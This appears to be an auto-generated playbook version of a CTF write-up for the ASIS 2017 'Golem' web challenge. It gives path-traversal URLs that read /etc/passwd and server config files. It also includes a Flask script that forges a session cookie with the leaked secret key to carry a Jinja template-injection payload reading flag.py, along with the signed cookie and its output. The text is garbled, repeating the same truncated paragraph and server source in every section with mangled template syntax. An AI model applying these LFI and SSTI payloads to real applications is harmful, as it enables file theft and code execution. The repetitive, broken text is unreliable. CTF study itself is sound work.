# golem

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-35436DD945569417`
> Repository: bl4de/ctf
> Original path: 2017/ASIS_CTF_2017/Golem/golem.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2017/ASIS_CTF_2017/Golem/golem.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** 2017
**Difficulty:** 

## Description

LFI: https://golem.asisctf.com/article?name=../../../etc/passwd https://golem.asisctf.com/article?name=../../../opt/serverPython/golem/flag.py WSGI: https://golem.asisctf.com/article?name=../../../proc/self/cmdline Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log Project init: https://golem.asisctf.com/article?name=../../../etc/uwsgi/apps-enabled/golem_proj.ini Article Content: [uwsgi] socket = 127.0.0.1:9090 plugin = python wsgi-file = /opt/serverPython/golem/server.py chdir = /opt/serverPython/golem process = 3 callable = app Server.py: https://golem.asisctf.com/article?name=../../..

## Concept

LFI: https://golem.asisctf.com/article?name=../../../etc/passwd https://golem.asisctf.com/article?name=../../../opt/serverPython/golem/flag.py WSGI: https://golem.asisctf.com/article?name=../../../proc/self/cmdline Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log Project init: https://golem.asisctf.com/article?name=../../../etc/uwsgi/apps-enabled/golem_proj.ini Article Content: [uwsgi] socket = 127.0.0.1:9090 plugin = python wsgi-file = /opt/serverPython/golem/server.py chdir = /opt/serverPython/golem process = 3 callable = app Server.py: https://golem.asisctf.com/article?name=../../..

## Objective

Reproduce the documented solution for golem and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- GOLEM
- GOLEM (command 2)
- GOLEM (command 3)

## Tools

python, file

## Phases

### analysis: GOLEM

LFI: https://golem.asisctf.com/article?name=../../../etc/passwd https://golem.asisctf.com/article?name=../../../opt/serverPython/golem/flag.py WSGI: https://golem.asisctf.com/article?name=../../../proc/self/cmdline Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log Project init: https://golem.asisctf.com/article?name=../../../etc/uwsgi/apps-enabled/golem_proj.ini Article Content: [uwsgi] soc

Documented artifact:
if golem is not None:
        golem = golem.replace(".", "").replace(
            "_", "").replace("{", "").replace("}", "")

    if "golem" not in session or session['golem'] is None:
        session['golem'] = golem

**Expected:** import os

from flask import (
    Flask,
    render_template,
    request,
    url_for,
    redirect,
    session,
    render_template_string
)
from flask.ext.session import Session

app = Flask(__name__)

execfile('flag.py')
execfile('key.py')

FLAG = flag
app.secret_key = key

@app.route("/golem", methods=["GET", "POST"])
def golem():
    if request.method != "POST":
        return redirect(url_for("index"))

    golem = request.form.get("golem") or None

    if golem is not None:
        golem = golem.replace(".", "").replace(
            "_", "").replace("{", "").replace("}", "")

    if "golem" not in session or session['golem'] is None:
        session['golem'] = golem

    template = None

    if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  a
...
eyJnb2xlbSI6eyIgYiI6ImUzc25KeTVmWDJOc1lYTnpYMTh1WDE5dGNtOWZYMXN5WFM1ZlgzTjFZbU5zWVhOelpYTmZYeWdwV3pRd1hTZ25abXhoWnk1d2VTY3BMbkpsWVdRb0tYMTkifX0.DJX3ag.zCBdRTSBIlK8eYIsDELS2_KQjkI

### analysis: GOLEM (command 2)

LFI: https://golem.asisctf.com/article?name=../../../etc/passwd https://golem.asisctf.com/article?name=../../../opt/serverPython/golem/flag.py WSGI: https://golem.asisctf.com/article?name=../../../proc/self/cmdline Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log Project init: https://golem.asisctf.com/article?name=../../../etc/uwsgi/apps-enabled/golem_proj.ini Article Content: [uwsgi] soc

```python
from flask import (
    Flask,
    session)
from flask.ext.session import Session

app = Flask(__name__)
app.secret_key = "7h15_5h0uld_b3_r34lly_53cur3d"

@app.route('/')
def hello_world():
    session["golem"] = "{{''.__class__.__mro__[2].__subclasses__()[40]('flag.py').read()}}" 

    print session
    return session["golem"]
```

**Expected:** import os

from flask import (
    Flask,
    render_template,
    request,
    url_for,
    redirect,
    session,
    render_template_string
)
from flask.ext.session import Session

app = Flask(__name__)

execfile('flag.py')
execfile('key.py')

FLAG = flag
app.secret_key = key

@app.route("/golem", methods=["GET", "POST"])
def golem():
    if request.method != "POST":
        return redirect(url_for("index"))

    golem = request.form.get("golem") or None

    if golem is not None:
        golem = golem.replace(".", "").replace(
            "_", "").replace("{", "").replace("}", "")

    if "golem" not in session or session['golem'] is None:
        session['golem'] = golem

    template = None

    if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  a
...
eyJnb2xlbSI6eyIgYiI6ImUzc25KeTVmWDJOc1lYTnpYMTh1WDE5dGNtOWZYMXN5WFM1ZlgzTjFZbU5zWVhOelpYTmZYeWdwV3pRd1hTZ25abXhoWnk1d2VTY3BMbkpsWVdRb0tYMTkifX0.DJX3ag.zCBdRTSBIlK8eYIsDELS2_KQjkI

### analysis: GOLEM (command 3)

LFI: https://golem.asisctf.com/article?name=../../../etc/passwd https://golem.asisctf.com/article?name=../../../opt/serverPython/golem/flag.py WSGI: https://golem.asisctf.com/article?name=../../../proc/self/cmdline Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log Project init: https://golem.asisctf.com/article?name=../../../etc/uwsgi/apps-enabled/golem_proj.ini Article Content: [uwsgi] soc

Documented artifact:
Hello : flag = '<REDACTED_FLAG>' , why you don't look at our article?

**Expected:** import os

from flask import (
    Flask,
    render_template,
    request,
    url_for,
    redirect,
    session,
    render_template_string
)
from flask.ext.session import Session

app = Flask(__name__)

execfile('flag.py')
execfile('key.py')

FLAG = flag
app.secret_key = key

@app.route("/golem", methods=["GET", "POST"])
def golem():
    if request.method != "POST":
        return redirect(url_for("index"))

    golem = request.form.get("golem") or None

    if golem is not None:
        golem = golem.replace(".", "").replace(
            "_", "").replace("{", "").replace("}", "")

    if "golem" not in session or session['golem'] is None:
        session['golem'] = golem

    template = None

    if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  a
...
eyJnb2xlbSI6eyIgYiI6ImUzc25KeTVmWDJOc1lYTnpYMTh1WDE5dGNtOWZYMXN5WFM1ZlgzTjFZbU5zWVhOelpYTmZYeWdwV3pRd1hTZ25abXhoWnk1d2VTY3BMbkpsWVdRb0tYMTkifX0.DJX3ag.zCBdRTSBIlK8eYIsDELS2_KQjkI

## Source

- Repository: `bl4de/ctf`
- Path: `2017/ASIS_CTF_2017/Golem/golem.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2017/ASIS_CTF_2017/Golem/golem.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
